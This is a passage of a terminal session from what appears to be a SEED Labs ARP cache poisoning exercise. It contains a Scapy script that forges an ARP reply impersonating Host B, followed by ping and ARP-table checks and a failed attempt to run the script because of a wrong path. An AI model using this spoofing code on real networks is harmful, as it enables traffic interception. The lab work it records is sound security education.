> IP_B = "10.9.0.6"
> MAC_M = "02:42:0a:09:00:69"
>
> ether = Ether(src=MAC_M, dst=MAC_A)
> arp = ARP(
> op=2,                       # 2 = ARP Reply
> psrc=IP_B,                  # Spoofed IP (claims to be Host B)
> hwsrc=MAC_M,                # Attacker MAC (Host M)
> pdst=IP_A,                  # Target IP (Host A)
> hwdst=MAC_A                 # Target MAC (Host A)
> )
>
> pkt = ether / arp
> print("[*] Sending spoofed ARP Reply to Host A...")
> sendp(pkt, iface="eth0")
> EOF
> [11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ chmod +x volumes/task1b_reply.py
> [11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ # 1. On Host A: Ping Host B once to generate a legitimate cache entry
> [11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ ping -c 1 10.9.0.6
> PING 10.9.0.6 (10.9.0.6) 56(84) bytes of data.
> 64 bytes from 10.9.0.6: icmp_seq=1 ttl=64 time=0.167 ms

--- 10.9.0.6 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.167/0.167/0.167/0.000 ms
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ arp -n
Address                  HWtype  HWaddress           Flags Mask            Iface
10.9.0.6                 ether   02:42:0a:09:00:06   C                     br-d82a14c4711c
10.0.2.2                 ether   52:54:00:12:35:00   C                     enp0s3
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ # 2. On Host M: Send the spoofed reply
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ python3 /volumes/task1b_reply.py
python3: can't open file '/volumes/task1b_reply.py': [Errno 2] No such file or directory
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ # 3. On Host A: Verify if cache was updated
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ arp -n
Address                  HWtype  HWaddress           Flags Mask            Iface
10.9.0.6                 ether   02:42:0a:09:00:06   C                     br-d82a14c4711c
10.0.2.2                 ether   52:54:00:12:35:00   C                     enp0s3
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$
